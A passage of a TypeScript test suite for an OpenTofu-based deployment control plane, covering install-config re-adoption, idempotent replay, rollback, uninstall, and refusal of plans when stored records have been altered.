  deployStore.preparePlanRun = async (input) => {
    observedIds.push(input.run.id);
    if (observedIds.length === 1) {
      firstSave.resolve();
      await releaseSave.promise;
    }
    return await originalPrepare(input);
  };
  const first = send();
  const observed = await Promise.race([
    firstSave.promise.then(() => true),
    first.then(() => false),
  ]);
  expect(observed).toBe(true);
  try {
    const retry = await send();
    expect(retry.run).toMatchObject({ type: "destroy_plan", status: "waiting_approval" });
    releaseSave.resolve();
    expect((await first).run.id).toBe(retry.run.id);
    expect(observedIds).toEqual([retry.run.id, retry.run.id]);
    const replay = await send();
    expect(replay.run).toEqual(retry.run);
    expect(observedIds).toHaveLength(2);
    expect(runner.planJobs).toHaveLength(initialPlans + 1);
    expect(runner.applyJobs).toHaveLength(initialApplies);
    expect(runner.destroyJobs).toHaveLength(0);
    expect(await deployStore.getCapsule(fixture.seeded.capsule.id)).toEqual(before);
    const runs = await operations.listRuns(fixture.seeded.workspace.id);
    expect(runs.filter((run) => run.type === "destroy_plan").map((run) => run.id)).toEqual([retry.run.id]);
    expect(runs.filter((run) => run.type === "destroy_apply")).toHaveLength(0);
  } finally {
    releaseSave.resolve();
    await first.catch(() => undefined);
    deployStore.preparePlanRun = originalPrepare;
  }
});

async function d1ConfigurationPlanRouteFixture(suffix: string): Promise<{
  readonly database: SqliteFakeD1;
  readonly fixture: Awaited<ReturnType<typeof configurationPlanRouteFixture>>;
}> {
  const database = new SqliteFakeD1();
  const deployStore = createCloudflareD1OpenTofuControlStore(database);
  const fixture = await configurationPlanRouteFixture(suffix, {
    deployStore,
    appOwnershipStore: new D1AppOwnershipStore(database, deployStore),
  });
  return { database, fixture };
}

async function resumeD1WorkspaceAtEpoch3(
  database: SqliteFakeD1,
  fixture: ReAdoptionRouteFixture,
): Promise<void> {
  const workspaceId = fixture.seeded.workspace.id;
  const active = await fixture.deployStore.getWorkspaceManagement(workspaceId);
  expect(active).toEqual({
    workspaceId,
    managementState: "active",
    managementEpoch: 1,
  });
  if (!active) throw new Error("D1 Workspace management row is missing");
  const drained = await fixture.deployStore.beginWorkspaceDraining(workspaceId, {
    workspaceId,
    managementState: "active",
    managementEpoch: active.managementEpoch,
  });
  expect(drained.status).toBe("started");
  const resumed = await database.prepare(
    "update workspaces set management_state = 'active', management_epoch = 3 where id = ? and management_state = 'draining'",
  ).bind(workspaceId).run();
  expect(resumed.meta?.changes).toBe(1);
  expect(await fixture.deployStore.getWorkspaceManagement(workspaceId)).toEqual({
    workspaceId,
    managementState: "active",
    managementEpoch: 3,
  });
}

async function configurationAuthoritySnapshot(
  fixture: Awaited<ReturnType<typeof reAdoptionRouteFixture>>,
) {
  const capsule = await fixture.operations.capsules.getCapsule(
    fixture.seeded.capsule.id,
  );
  const bindingSet = await fixture.operations.capsules
    .getProviderBindingSetByCapsule(capsule.id, capsule.environment);
  return {
    capsuleDigest: await stableJsonDigest(capsule),
    installConfigId: capsule.installConfigId,
    providerBindingSetDigest: bindingSet
      ? await stableJsonDigest(bindingSet)
      : undefined,
    executionAuthorityEpoch:
      await fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(
        capsule.id,
      ),
  };
}

function configurationInstallingPrincipalBlueprint() {
  return {
    key: "launcher",
    name: "example.launcher",
    spec: {
      type: "interface.ui.surface",
      version: "1",
      document: { launcher: true },
      inputs: {
        url: { source: "literal", value: "https://example.test" },
      },
      access: { visibility: "workspace" },
    },
    bindings: [
      {
        key: "installer",
        subject: { source: "installing_principal" },
        permissions: ["ui.open"],
        delivery: { type: "none" },
      },
    ],
  } as const;
}

async function applyRevisedSourceSnapshot(
  fixture: Awaited<ReturnType<typeof reAdoptionRouteFixture>>,
  suffix: string,
): Promise<SourceSnapshot> {
  const original = await fixture.operations.getSourceSnapshot(
    fixture.seeded.snapshot.id,
  );
  const revised: SourceSnapshot = {
    ...original,
    id: `snap_revised_${suffix}`,
    resolvedCommit: "b".repeat(40),
    archiveRef:
      `workspaces/${original.workspaceId}/sources/${original.sourceId}/snapshots/snap_revised_${suffix}/source.tar.zst`,
    fetchedAt: "2026-09-04T00:00:00.000Z",
  };
  await fixture.deployStore.putSourceSnapshot(revised);
  const planned = await fixture.operations.createCapsulePlan(
    fixture.seeded.capsule.id,
    {
      sourceSnapshotId: revised.id,
      actor: "source-revision-regression",
    },
  );
  expect(planned.planRun.sourceSnapshotId).toBe(revised.id);
  if (!planned.planRun.planDigest) {
    throw new Error(`source revision Plan did not complete: ${JSON.stringify(planned.planRun)}`);
  }
  const applied = await fixture.operations.createApplyRun({
    planRunId: planned.planRun.id,
    expected: applyExpectedGuardFromPlanRun(planned.planRun),
  });
  expect(applied.applyRun.status).toBe("succeeded");
  expect(applied.capsule?.currentStateGeneration).toBe(1);
  expect(
    (await fixture.operations.getCapsuleAdoptedSourceRevision(
      fixture.seeded.capsule.id,
    ))?.sourceSnapshotId,
  ).toBe(revised.id);
  return revised;
}

async function testGenericOpenTofuVariableContractDigest(
  inputs: readonly RepositoryInstallUxInput[],
  modulePath: string,
): Promise<string> {
  return await stableJsonDigest({
    contract: "takosumi.generic-opentofu-variable-contract/v1",
    modulePath,
    declarations: inputs
      .map((input) => ({
        name: input.name,
        type: input.type ?? "string",
        hasDefault:
          input.source.kind === "module_default" || input.required === false,
      }))
      .sort((left, right) =>
        left.name < right.name ? -1 : left.name > right.name ? 1 : 0
      ),
  });
}

function reAdoptionBody(
  fixture: Awaited<ReturnType<typeof reAdoptionRouteFixture>>,
  authorityGuard: string,
) {
  return {
    baseInstallConfigId: fixture.baseInstallConfig.id,
    sourceSnapshotId: fixture.seeded.snapshot.id,
    reason: "Adopt the reviewed immutable Takos profile",
    expected: { authorityGuard },
  };
}

async function seedRouteCommittedPostApplyRecovery(
  fixture: Awaited<ReturnType<typeof reAdoptionRouteFixture>>,
  suffix: string,
) {
  const capsule = await fixture.operations.capsules.getCapsule(
    fixture.seeded.capsule.id,
  );
  const failedApplyRunId = `apply_failed_post_apply_route_${suffix}`;
  const planRunId = `plan_failed_post_apply_route_${suffix}`;
  const stateVersionId = `state_failed_post_apply_route_${suffix}`;
  const outputId = `output_failed_post_apply_route_${suffix}`;
  const stateGeneration = 3;
  const current = {
    ...capsule,
    status: "error" as const,
    currentStateVersionId: stateVersionId,
    currentOutputId: outputId,
    currentStateGeneration: stateGeneration,
  };
  const stateVersion: StateVersion = {
    id: stateVersionId,
    workspaceId: current.workspaceId,
    capsuleId: current.id,
    environment: current.environment,
    generation: stateGeneration,
    stateRef: `private/state/ref/${suffix}`,
    digest: `sha256:${"a".repeat(64)}`,
    createdByRunId: failedApplyRunId,
    createdAt: "2026-08-26T00:00:00.000Z",
  };
  const output: Output = {
    id: outputId,
    workspaceId: current.workspaceId,
    capsuleId: current.id,
    stateGeneration,
    rawArtifactRef: `private/output/ref/${suffix}`,
    publicOutputs: {},
    workspaceOutputs: {},
    outputDigest: `sha256:${"b".repeat(64)}`,
    createdAt: "2026-08-26T00:00:00.000Z",
  };
  const planRun: PlanRun = {
    id: planRunId,
    workspaceId: current.workspaceId,
    capsuleId: current.id,
    capsuleContext: {
      workspaceId: current.workspaceId,
      capsuleId: current.id,
      environment: current.environment,
    },
    capsuleCurrentStateVersionId: null,
    capsuleExecutionAuthorityEpoch: 1,
    source: {
      kind: "git",
      url: fixture.seeded.source.url,
      commit: fixture.seeded.snapshot.resolvedCommit,
    },
    sourceSnapshotId: fixture.seeded.snapshot.id,
    sourceDigest: `sha256:${"1".repeat(64)}`,
    operation: "update",
    runnerProfileId: "opentofu-default",
    variablesDigest: `sha256:${"2".repeat(64)}`,
    requiredProviders: [],
    status: "succeeded",
    policy: { status: "passed", reasons: [], checkedAt: 1 },
    policyDecisionDigest: `sha256:${"3".repeat(64)}`,
    planDigest: `sha256:${"4".repeat(64)}`,
    planArtifact: {
      kind: "runner-local",
      ref: `runner-local://plan/${planRunId}`,
      digest: `sha256:${"4".repeat(64)}`,
    },
    baseStateGeneration: stateGeneration - 1,
    appliedApplyRunId: failedApplyRunId,
    auditEvents: [],
    createdAt: 1,
    updatedAt: 2,
  };
  const failedApply: ApplyRun = {
    id: failedApplyRunId,
    planRunId,
    workspaceId: current.workspaceId,
    capsuleId: current.id,
    operation: "update",
    runnerProfileId: "opentofu-default",
    status: "failed",
    expected: applyExpectedGuardFromPlanRun(planRun),
    stateBackend: { kind: "managed", ref: "state" } as never,
    stateLock: { status: "recorded", backendRef: "state" },
    stateVersionId,
    outputId,
    auditEvents: [
      {
        id: `audit_completed_route_${suffix}`,
        type: "apply.completed",
        at: 2,
        data: { stateVersionId, outputId },
      },
      {
        id: `audit_failed_route_${suffix}`,
        type: "apply.failed",
        at: 2,
        data: {
          providerDispatched: true,
          providerApplySucceeded: true,
          lifecycleActionPhase: "post_apply",
          lifecycleActionStatus: "failed",
        },
      },
    ],
    createdAt: 1,
    updatedAt: 2,
    startedAt: 1,
    finishedAt: 2,
  };
  await fixture.deployStore.putCapsule(current);
  await fixture.deployStore.putStateVersion(stateVersion);
  await fixture.deployStore.putOutput(output);
  await fixture.deployStore.putPlanRun(planRun);
  await fixture.deployStore.putApplyRun(failedApply);
  return { current, stateVersion, output, planRun, failedApply };
}

test("re-adoption uses a sealed exact post-apply receipt without promoting runtime state", async () => {
  const fixture = await reAdoptionRouteFixture("post-apply-recovery");
  const recovery = await seedRouteCommittedPostApplyRecovery(
    fixture,
    "post-apply-recovery",
  );
  const capsulePath = `/api/v1/capsules/${recovery.current.id}`;
  const capsuleGet = await controlJson<{
    readonly installConfigReAdoption: { readonly authorityGuard: string };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "GET",
      path: capsulePath,
    },
    200,
  );
  const publicGetJson = JSON.stringify(capsuleGet);
  expect(publicGetJson).not.toContain(recovery.failedApply.id);
  expect(publicGetJson).not.toContain(recovery.stateVersion.stateRef);
  expect(publicGetJson).not.toContain(recovery.output.rawArtifactRef);

  const body = reAdoptionBody(
    fixture,
    capsuleGet.installConfigReAdoption.authorityGuard,
  );
  const path = `${capsulePath}/install-config-re-adoptions`;
  const adopted = await controlJson<{
    readonly capsule: {
      readonly installConfigId: string;
      readonly status: string;
      readonly currentStateVersionId?: string;
      readonly currentStateGeneration: number;
    };
    readonly installConfigReAdoption: {
      readonly replayed: boolean;
      readonly targetInstallConfigId: string;
    };
  }>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "re-adopt-post-apply-recovery-v1" },
      body,
    },
    200,
  );
  expect(adopted.capsule).toMatchObject({
    status: "error",
    currentStateVersionId: recovery.stateVersion.id,
    currentStateGeneration: recovery.stateVersion.generation,
  });
  expect(fixture.runner.planJobs).toHaveLength(0);
  expect(fixture.runner.applyJobs).toHaveLength(0);
  expect(
    await fixture.deployStore.getCapsuleRuntimeSafety(recovery.current.id),
  ).toEqual({
    phase: "unknown",
    runId: recovery.failedApply.id,
    runType: "apply",
  });
  expect(
    await fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(
      recovery.current.id,
    ),
  ).toBe(2);

  const reboundCapsule = await fixture.operations.capsules.getCapsule(
    recovery.current.id,
  );
  expect({
    ...reboundCapsule,
    installConfigId: recovery.current.installConfigId,
    updatedAt: recovery.current.updatedAt,
  }).toEqual(recovery.current);

  const target = await fixture.operations.capsules.getInstallConfig(
    adopted.installConfigReAdoption.targetInstallConfigId,
  );
  expect(target.runtimeBindingMaterialization).toEqual(
    fixture.baseInstallConfig.runtimeBindingMaterialization,
  );
  // Lost-ack replay is sealed by the immutable target receipt. Once the pointer
  // moved, later row drift cannot cause another authority transition.
  await fixture.deployStore.putOutput({
    ...recovery.output,
    outputDigest: `sha256:${"9".repeat(64)}`,
  });
  const replay = await controlJson<typeof adopted>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path,
      headers: { "idempotency-key": "re-adopt-post-apply-recovery-v1" },
      body,
    },
    200,
  );
  expect(replay.installConfigReAdoption).toMatchObject({
    replayed: true,
    targetInstallConfigId:
      adopted.installConfigReAdoption.targetInstallConfigId,
  });
  expect(
    await fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(
      recovery.current.id,
    ),
  ).toBe(2);

  expect(target.internal?.reAdoption?.committedPostApplyRecovery).toMatchObject({
    failedApplyRunId: recovery.failedApply.id,
    stateVersionId: recovery.stateVersion.id,
    outputId: recovery.output.id,
    stateGeneration: recovery.stateVersion.generation,
    evidenceDigest: expect.stringMatching(/^sha256:[0-9a-f]{64}$/u),
  });
  const publicTarget = await controlJson<unknown>(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "GET",
      path:
        `/api/v1/capsule-configs/${adopted.installConfigReAdoption.targetInstallConfigId}`,
    },
    200,
  );
  const publicTargetJson = JSON.stringify(publicTarget);
  expect(publicTargetJson).not.toContain("committedPostApplyRecovery");
  expect(publicTargetJson).not.toContain(recovery.failedApply.id);
  expect(publicTargetJson).not.toContain(recovery.stateVersion.stateRef);
  expect(publicTargetJson).not.toContain(recovery.output.rawArtifactRef);
});

test("a saved re-adoption can be reviewed when an older Plan used a different snapshot", async () => {
  const fixture = await reAdoptionRouteFixture("pinned-review");
  await seedProviderConnections(fixture.deployStore, fixture.seeded.capsule);
  await applyRevisedSourceSnapshot(fixture, "pinned-review");
  const capsuleId = fixture.seeded.capsule.id;
  const authority = {
    operations: fixture.operations, store: fixture.accountStore, cookie: fixture.cookie,
  };
  const path = `/api/v1/capsules/${capsuleId}`;
  const previousPlanId = (await fixture.operations.listRuns(fixture.seeded.workspace.id))
    .find((run) => run.type === "plan")!.id;
  const { planRun: previousPlan } = await fixture.operations.getPlanRun(previousPlanId);
  await controlJson({
    ...authority, method: "POST", path: `${path}/install-config-re-adoptions`,
    headers: { "idempotency-key": "re-adopt-pinned-review-v1" },
    body: {
      ...reAdoptionBody(fixture, await readReAdoptionGuard(fixture)),
      reviewedUserVariables: { public_url: TAKOS_PUBLIC_ORIGIN },
    },
  }, 200);
  const capsule = await fixture.operations.capsules.getCapsule(capsuleId);
  const legacyPlanId = "plan_pinned_review_wrong_snapshot";
  const timestamp = Date.now() + 1;
  await fixture.deployStore.putPlanRun({
    ...previousPlan, id: legacyPlanId, operation: "update", appliedApplyRunId: undefined,
    capsuleCurrentStateVersionId: capsule.currentStateVersionId,
    capsuleExecutionAuthorityEpoch: await fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(capsuleId),
    baseStateGeneration: capsule.currentStateGeneration, createdAt: timestamp, updatedAt: timestamp,
  });

  const { app } = await controlJson<CapsuleAppResponse>({
    ...authority, method: "GET", path: `${path}/app`,
  }, 200);
  expect(app.latestRun?.id).toBe(legacyPlanId);
  expect(app.progress.review).toBeUndefined();
  expect(app.version.savedReAdoption).toEqual({
    ref: fixture.seeded.snapshot.ref, commit: fixture.seeded.snapshot.resolvedCommit,
  });
  const refused = await controlJson<{ error: { details: { reason: string } } }>({
    ...authority, method: "POST", path: `/api/v1/runs/${legacyPlanId}/apply`,
  }, 409);
  expect(refused.error.details.reason).toBe("re_adoption_target_changed");
  expect(fixture.runner.applyJobs).toHaveLength(1);
});

async function seedRetainedStateRestore(
  fixture: Awaited<ReturnType<typeof reAdoptionRouteFixture>>,
  stateVersionId?: string,
) {
  const { deployStore, operations, seeded } = fixture;
  const capsule = await operations.capsules.getCapsule(seeded.capsule.id);
  const source = (await deployStore.getStateVersion(stateVersionId ?? capsule.currentStateVersionId!))!;
  const restoreId = `restore_${capsule.id}`;
  const restored = {
    ...source, id: `${source.id}_restored`, generation: capsule.currentStateGeneration + 1,
    createdByRunId: restoreId, createdAt: new Date().toISOString(),
  };
  await deployStore.putBackupRun({
    id: restoreId, type: "restore", status: "succeeded", createdBy: "user_test",
    workspaceId: source.workspaceId, capsuleId: source.capsuleId, environment: source.environment,
    restoreStateGeneration: source.generation, restoredFromStateVersionId: source.id,
    restoredStateVersionId: restored.id, createdAt: restored.createdAt,
  });
  await deployStore.putStateVersion(restored);
  await deployStore.putCapsule({ ...capsule, currentStateVersionId: restored.id, currentStateGeneration: restored.generation });
  return restored.generation;
}

test.each(["verified", "damaged history", "damaged after review", "different runtime declarations", "write-only input"] as const)(
  "rollback resolves the selected StateVersion's inputs with %s",
  async (scenario) => {
    const suffix = `rollback-applied-inputs-${scenario.replaceAll(" ", "-")}`;
    const writeOnlyInput = scenario === "write-only input";
    const { fixture, database } = await d1ReAdoptionRouteFixture(suffix, writeOnlyInput ? {
      repositoryInputs: [
        { name: "public_url", source: { kind: "user" }, type: "string", required: true, label: { ja: "公開URL", en: "Public URL" } },
        { name: "api_token", source: { kind: "user" }, type: "string", required: false, label: { ja: "試験用入力", en: "Fixture input" } },
      ],
    } : {});
    await applyRevisedSourceSnapshot(fixture, suffix);
    const { operations, deployStore, runner, seeded } = fixture;
    const capsulePath = `/api/v1/capsules/${seeded.capsule.id}`;
    const initial = await operations.capsules.getCapsule(seeded.capsule.id);
    const authority = { operations, store: fixture.accountStore, cookie: fixture.cookie };
    const save = async (publicUrl: string, key: string, sourceSnapshotId = seeded.snapshot.id) => controlJson({
      ...authority, method: "POST", path: `${capsulePath}/install-config-re-adoptions`,
      headers: { "idempotency-key": key },
      body: {
        ...reAdoptionBody(fixture, await readReAdoptionGuard(fixture)),
        sourceSnapshotId,
        reviewedUserVariables: { public_url: publicUrl, ...(writeOnlyInput ? { api_token: key } : {}) },
      },
    }, 200);
    const applySettings = async (publicUrl: string, key: string, sourceSnapshotId?: string) => {
      await save(publicUrl, key, sourceSnapshotId);
      const { planRun } = await operations.createCapsulePlan(seeded.capsule.id, { actor: "user_test" });
      expect(runner.planJobs.at(-1)?.variables.public_url).toBe(publicUrl);
      return await operations.createApplyRun({
        planRunId: planRun.id,
        expected: applyExpectedGuardFromPlanRun(planRun),
      });
    };
    const targetUrl = "https://selected-version.example.test";
    const target = await applySettings(targetUrl, "save-rollback-fixture-target-settings");
    expect(target.applyRun.status).toBe("succeeded");
    expect(target.capsule?.currentStateGeneration).toBe(2);
    const originalSnapshot = await operations.getSourceSnapshot(seeded.snapshot.id);
    if (originalSnapshot.repositoryManifest?.status !== "present") throw new Error("fixture manifest required");
    const newerSnapshotId = `snap_rollback_new_module_${suffix}`;
    const manifest = originalSnapshot.repositoryManifest.document;
    const newerModule = "deploy/reviewed";
    await deployStore.putSourceSnapshot({
      ...originalSnapshot,
      id: newerSnapshotId,
      resolvedCommit: "a".repeat(40),
      repositoryModules: repositoryModules([newerModule]),
      repositoryManifest: {
        status: "present", digest: await stableJsonDigest({ fixture: newerModule }),
        document: { ...manifest, install: { modules: { [newerModule]: manifest.install.modules["."]! } } },
      },
    });
    const updated = await applySettings("https://updated.example.test", "save-rollback-fixture-updated-settings", newerSnapshotId);
    expect(updated.applyRun.status).toBe("succeeded");
    expect(updated.capsule?.currentStateGeneration).toBe(3);
    expect(runner.planJobs.at(-1)?.planRun.source).toMatchObject({ modulePath: newerModule });

    await save("https://not-applied.example.test", "save-rollback-fixture-pending-settings", newerSnapshotId);
    const before = await operations.capsules.getCapsule(seeded.capsule.id);
    const readCurrent = () => operations.capsules.getCapsule(seeded.capsule.id);
    const retainedState = {
      installConfigId: before.installConfigId,
      currentStateVersionId: before.currentStateVersionId,
      currentStateGeneration: before.currentStateGeneration,
      currentOutputId: before.currentOutputId,
    };
    const incompatible = scenario === "different runtime declarations";
    const stateVersionId = incompatible ? initial.currentStateVersionId! : target.capsule!.currentStateVersionId!;
    const reviewInput = {
      ...authority, method: "POST" as const,
      path: `/api/v1/state-versions/${stateVersionId}/rollback-plan`,
      headers: { "idempotency-key": "review-original-rollback-settings" },
    };
    const damageTarget = async () => {
      const amended = await database.prepare(
        "update install_configs set record_json = json_set(record_json, '$.variableMapping.public_url', ?) where id = ?",
      ).bind("https://damaged.example.test", target.capsule!.installConfigId).run();
      expect(amended.meta?.changes).toBe(1);
    };
    if (scenario === "damaged history") await damageTarget();
    if (scenario === "damaged history" || incompatible || writeOnlyInput) {
      const refusal = await controlJson<{ error: { details: { reason: string } } }>(reviewInput, 409);
      expect(refusal.error.details.reason).toBe(incompatible
        ? "rollback_runtime_declarations_changed" : "rollback_applied_variables_unproven");
      expect(runner.planJobs).toHaveLength(3);
      expect(runner.applyJobs).toHaveLength(3);
      expect(await readCurrent()).toMatchObject(retainedState);
      return;
    }
    const review = () => controlJson<{ run: { id: string } }>(reviewInput, 201);
    const { run } = await review();
    expect((await review()).run.id).toBe(run.id);
    expect(runner.planJobs).toHaveLength(4);
    const rollbackJob = runner.planJobs.at(-1)!;
    expect(rollbackJob.planRun.sourceSnapshotId).toBe((await deployStore.getPlanRun(target.applyRun.planRunId))?.sourceSnapshotId);
    expect(rollbackJob.planRun.source).toEqual((await deployStore.getPlanRun(target.applyRun.planRunId))?.source);
    expect(rollbackJob.variables.public_url).toBe(targetUrl);
    expect(await readCurrent()).toMatchObject(retainedState);
    expect(runner.applyJobs).toHaveLength(3);

    const rollback = (await deployStore.getPlanRun(run.id))!;
    const applyRollback = () => operations.createApplyRun({
      planRunId: rollback.id,
      expected: applyExpectedGuardFromPlanRun(rollback),
    });
    if (scenario === "damaged after review") {
      await damageTarget();
      await expect(applyRollback()).rejects.toMatchObject({
        code: "failed_precondition", details: { reason: "rollback_applied_variables_unproven" },
      });
      expect(runner.applyJobs).toHaveLength(3);
      expect(await readCurrent()).toMatchObject(retainedState);
      return;
    }
    const restored = await applyRollback();
    expect(restored.applyRun.status).toBe("succeeded");
    expect(restored.capsule?.currentStateGeneration).toBe(4);
    expect(restored.capsule?.installConfigId).toBe(before.installConfigId);
    const currentSettings = await operations.capsules.getInstallConfig(before.installConfigId);
    expect(await operations.readPendingRepositoryReAdoptionReceipt?.(restored.capsule!, currentSettings)).toMatchObject({
      sourceSnapshotId: newerSnapshotId,
    });
    await expect(operations.createCapsulePlan(seeded.capsule.id, {
      actor: "user_test", sourceSnapshotId: originalSnapshot.id,
    })).rejects.toMatchObject({ details: { reason: "re_adoption_target_changed" } });
    const manualReview = await operations.createCapsulePlan(seeded.capsule.id, { actor: "user_test" });
    expect(manualReview.planRun.sourceSnapshotId).toBe(newerSnapshotId);
    expect(runner.planJobs.at(-1)?.variables.public_url).toBe("https://not-applied.example.test");
    expect(runner.applyJobs).toHaveLength(4);
    const removed = await controlJson<{ run: { id: string } }>({
      ...authority, method: "DELETE", path: `${capsulePath}?immediate=true`,
      headers: { "idempotency-key": "review-removal-after-rollback" },
    }, 202);
    const destroyJob = runner.planJobs.at(-1)!;
    expect(destroyJob.planRun.id).toBe(removed.run.id);
    expect(destroyJob.variables.public_url).toBe(targetUrl);
    expect(runner.destroyJobs).toHaveLength(0);
  },
);

test.each(["complete", "restored", "restored-older", "partial", "restored-partial", "policy-baked", "unproven"] as const)("uninstall uses the applied settings for a %s deletion", async (outcome) => {
  const suffix = `pending-re-adoption-uninstall-${outcome}`;
  const { database, fixture } = await d1ReAdoptionRouteFixture(suffix);
  await seedProviderConnections(fixture.deployStore, fixture.seeded.capsule);
  const appliedSnapshot = await applyRevisedSourceSnapshot(fixture, suffix);
  const { operations, runner, seeded } = fixture;
  const firstStateId = (await operations.capsules.getCapsule(seeded.capsule.id)).currentStateVersionId!;
  const authority = { operations, store: fixture.accountStore, cookie: fixture.cookie };
  const path = `/api/v1/capsules/${seeded.capsule.id}`;
  const save = async (publicUrl: string, key: string) => controlJson({
    ...authority, method: "POST", path: `${path}/install-config-re-adoptions`,
    headers: { "idempotency-key": key },
    body: {
      ...reAdoptionBody(fixture, await readReAdoptionGuard(fixture)),
      reviewedUserVariables: { public_url: publicUrl },
    },
  }, 200);
  const firstPendingUrl = "https://first-pending.example.test";
  await save(firstPendingUrl, "uninstall-after-first-re-adoption");
  if (outcome === "restored-older") {
    const { planRun } = await operations.createCapsulePlan(seeded.capsule.id, { actor: "user_test" });
    expect(runner.planJobs.at(-1)?.variables.public_url).toBe(firstPendingUrl);
    const applied = await operations.createApplyRun({ planRunId: planRun.id, expected: applyExpectedGuardFromPlanRun(planRun) });
    expect(applied.applyRun.status).toBe("succeeded");
    expect(applied.capsule?.currentStateGeneration).toBe(2);
  }
  const pendingUrl = "https://latest-pending.example.test";
  await save(pendingUrl, "uninstall-after-latest-re-adoption");
  if (outcome === "policy-baked") {
    const workspace = (await fixture.deployStore.getWorkspace(seeded.workspace.id))!;
    await fixture.deployStore.putWorkspace({
      ...workspace, policy: { allowedProviders: [FIXTURE_CLOUDFLARE_PROVIDER] },
    });
    const bake = await planWorkspacePolicyBake(fixture.deployStore);
    expect((await applyWorkspacePolicyBake(fixture.deployStore, bake.digest)).baked).toEqual([seeded.capsule.id]);
  }
  const beforeDestroy = await operations.capsules.getCapsule(seeded.capsule.id);
  const pending = await operations.capsules.getInstallConfig(beforeDestroy.installConfigId);
  expect(pending.variableMapping.public_url).toBe(pendingUrl);
  if (outcome === "policy-baked") {
    expect(pending.internal?.reAdoption).toBeUndefined();
    expect(pending.internal?.workspacePolicyBake).toBeDefined();
  }
  if (outcome === "unproven") {
    const predecessorId = pending.internal!.reAdoption!.previousInstallConfigId;
    const amended = await database.prepare(
      "update install_configs set record_json = json_set(record_json, '$.variableMapping.public_url', ?) where id = ?",
    ).bind("https://different.example.test", predecessorId).run();
    expect(amended.meta?.changes).toBe(1);
    expect((await operations.capsules.getInstallConfig(predecessorId)).variableMapping.public_url)
      .toBe("https://different.example.test");
    const response = await controlJson<{ error: { details: { reason: string } } }>({
      ...authority, method: "DELETE", path: `${path}?immediate=true`,
      headers: { "idempotency-key": "unproven-destroy-config" },
    }, 409);
    expect(response.error.details.reason).toBe("destroy_applied_variables_unproven");
    expect(runner.planJobs).toHaveLength(1);
    expect(runner.destroyJobs).toHaveLength(0);
    expect(await operations.capsules.getCapsule(seeded.capsule.id)).toEqual(beforeDestroy);
    return;
  }
  const destroyPlan = (key: string) => controlJson<{ run: { id: string } }>({
    ...authority, method: "DELETE", path: `${path}?immediate=true`,
    headers: { "idempotency-key": key },
  }, 202);
  if (outcome === "restored") await seedRetainedStateRestore(fixture);
  if (outcome === "restored-older") expect(await seedRetainedStateRestore(fixture, firstStateId)).toBe(3);
  const { run } = await destroyPlan("destroy-applied-config");
  const destroy = runner.planJobs.at(-1)!;
  expect(destroy.planRun.id).toBe(run.id);
  expect(destroy.planRun.operation).toBe("destroy");
  expect(destroy.planRun.sourceSnapshotId).toBe(appliedSnapshot.id);
  expect(destroy.variables.public_url).toBe(TAKOS_PUBLIC_ORIGIN);
  expect(runner.destroyJobs).toHaveLength(0);

  const partialFailure = outcome === "partial" || outcome === "restored-partial";
  runner.destroy = async job => {
    runner.destroyJobs.push(job);
    return {
      ...(partialFailure ? { providerExecutionFailure: { kind: "provider_execution_failed", statePersistence: "persisted" } as const } : {}),
      providerInstallation: [FIXTURE_CLOUDFLARE_MIRROR_EVIDENCE],
      stateDigest: STATE_DIGEST,
      executionEvidence: fixtureExecutionEvidence(job, "destroy", partialFailure ? { outcome: "provider_failed_state_persisted" } : {}),
    };
  };
  await controlJson({ ...authority, method: "POST", path: `/api/v1/runs/${run.id}/approve` }, 200);
  const attempted = await controlJson<{ run: { status: string } }>({ ...authority, method: "POST", path: `/api/v1/runs/${run.id}/apply` }, 201);
  expect(runner.destroyJobs).toHaveLength(1);
  expect(runner.applyJobs).toHaveLength(outcome === "restored-older" ? 2 : 1);
  if (!partialFailure) {
    expect(attempted.run).toMatchObject({ status: "succeeded" });
    expect((await operations.capsules.getCapsule(seeded.capsule.id)).status).toBe("destroyed");
    return;
  }
  expect(attempted.run.status).toBe("failed");
  const partial = await operations.capsules.getCapsule(seeded.capsule.id);
  expect(partial.status).toBe("error");
  expect(partial.currentStateGeneration).toBe(beforeDestroy.currentStateGeneration + 1);
  expect(runner.destroyJobs).toHaveLength(1);

  const retryGeneration = outcome === "restored-partial" ? await seedRetainedStateRestore(fixture) : partial.currentStateGeneration;
  const retry = (await destroyPlan("destroy-after-partial-state")).run;
  expect(runner.planJobs.at(-1)).toMatchObject({
    planRun: { id: retry.id, sourceSnapshotId: appliedSnapshot.id, baseStateGeneration: retryGeneration },
    variables: { public_url: TAKOS_PUBLIC_ORIGIN },
  });
  const beforeApproval = await operations.capsules.getCapsule(seeded.capsule.id);
  expect(beforeApproval.installConfigId).toBe(beforeDestroy.installConfigId);
  expect(runner.destroyJobs).toHaveLength(1);
});

test("re-adoption guard becomes stale when an exact recovery row drifts", async () => {
  const fixture = await reAdoptionRouteFixture("post-apply-stale-guard");
  const recovery = await seedRouteCommittedPostApplyRecovery(
    fixture,
    "post-apply-stale-guard",
  );
  const authorityGuard = await readReAdoptionGuard(fixture);
  await fixture.deployStore.putOutput({
    ...recovery.output,
    outputDigest: `sha256:${"9".repeat(64)}`,
  });
  await controlJson(
    {
      operations: fixture.operations,
      store: fixture.accountStore,
      cookie: fixture.cookie,
      method: "POST",
      path:
        `/api/v1/capsules/${recovery.current.id}/install-config-re-adoptions`,
      headers: { "idempotency-key": "re-adopt-post-apply-stale-v1" },
      body: {
        ...reAdoptionBody(fixture, authorityGuard),
        reviewedUserVariables: { public_url: TAKOS_PUBLIC_ORIGIN },
      },
    },
    409,
  );
  expect(
    (await fixture.operations.capsules.getCapsule(recovery.current.id))
      .installConfigId,
  ).toBe(recovery.current.installConfigId);
  expect(
    await fixture.operations.capsules.getCapsuleExecutionAuthorityEpoch(
      recovery.current.id,
    ),
  ).toBe(1);
  expect(
    (await fixture.deployStore.listInstallConfigs(recovery.current.workspaceId))
      .filter((config) => config.internal?.reAdoption).length,
  ).toBe(0);
});

test("re-adoption uses only the public guard, preserves Takos origin, and does not use the OIDC clock as config authority", async () => {
